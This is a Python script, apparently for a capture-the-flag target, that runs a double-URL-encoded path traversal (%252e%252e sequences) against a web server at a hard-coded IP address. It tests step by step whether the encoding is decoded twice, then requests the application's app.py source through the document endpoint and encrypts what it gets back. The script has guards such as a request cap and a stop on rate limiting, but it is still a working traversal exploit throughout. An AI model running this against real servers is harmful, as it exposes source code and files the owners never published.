#!/usr/bin/env python3
"""E-ALT-008: guarded double-URL-decode differential against authorized Meridian CTF.
No POST. No page content in logs except encrypted bytes if deep read is reached.
"""
import base64,hashlib,json,subprocess,time,urllib.error,urllib.request
from pathlib import Path
BASE='http://89.108.127.99:8097'
PUB=Path(__file__).with_name('alt07_public.pem')
opener=urllib.request.build_opener(urllib.request.ProxyHandler({}))
calls=0
last=0.
def get(label,path):
    global calls,last
    if calls>=8:raise RuntimeError('Request cap reached')
    if last:time.sleep(max(0,2.4-(time.monotonic()-last)))
    last=time.monotonic()
    req=urllib.request.Request(BASE+path,method='GET',headers={'User-Agent':'Meridian-CTF-ALT08/1.0'})
    try:
        with opener.open(req,timeout=12) as res:status=res.status; body=res.read(100001)
    except urllib.error.HTTPError as e:status=e.code;body=e.read(100001)
    calls+=1
    row={'label':label,'status':status,'size':len(body),'sha256':hashlib.sha256(body).hexdigest(),
         'truncated':len(body)>100000}
    print('ALT08',json.dumps(row))
    if status==429:raise RuntimeError('Rate limited; stop immediately')
    return status,body
def equal(a,b):
    return a[0]==200 and b[0]==200 and len(a[1])<=100000 and a[1]==b[1]
def encrypt_bytes(source):
    out=[]
    for i in range(0,min(4000,len(source)),160):
        proc=subprocess.run(['openssl','pkeyutl','-encrypt','-pubin','-inkey',str(PUB),
                             '-pkeyopt','rsa_padding_mode:oaep','-pkeyopt','rsa_oaep_md:sha256'],
                            input=source[i:i+160],capture_output=True,check=True)
        out.append(base64.b64encode(proc.stdout).decode())
    return out
def main():
    try:
        base=get('manifest_control','/api/documents/compatibility/manifest.json')
        if base[0]!=200:return
        alias=get('double_encoded_filename','/api/documents/compatibility/%256danifest.json')
        if not equal(base,alias):
            print('ALT08 Double decoding not confirmed; guarded stop');return
        dot=get('double_encoded_dot','/api/documents/compatibility/%252e/manifest.json')
        parent=get('double_encoded_parent','/api/documents/compatibility/x/%252e%252e/manifest.json')
        if not (equal(dot,base) or equal(parent,base)):
            print('ALT08 No dot segment equivalence; guarded stop');return
        migration=get('migration_control','/api/documents/clearing-migration-note.txt')
        if migration[0]!=200:return
        move=get('parent_public_note','/api/documents/compatibility/%252e%252e/clearing-migration-note.txt')
        if not equal(move,migration):
            print('ALT08 No parent document equivalence; guarded stop');return
        result=get('known_python_source','/api/documents/compatibility/%252e%252e/%252e%252e/%252e%252e/app.py')
        print('ALT08_SOURCE_ENCRYPTED',json.dumps({'http':result[0],
            'encrypted_body_chunks':encrypt_bytes(result[1]),
            'possible_flag':b'CTF365{' in result[1]}))
    except (OSError,ValueError,RuntimeError) as e:
        print('ALT08 halted',type(e).__name__)
if __name__=='__main__':main()
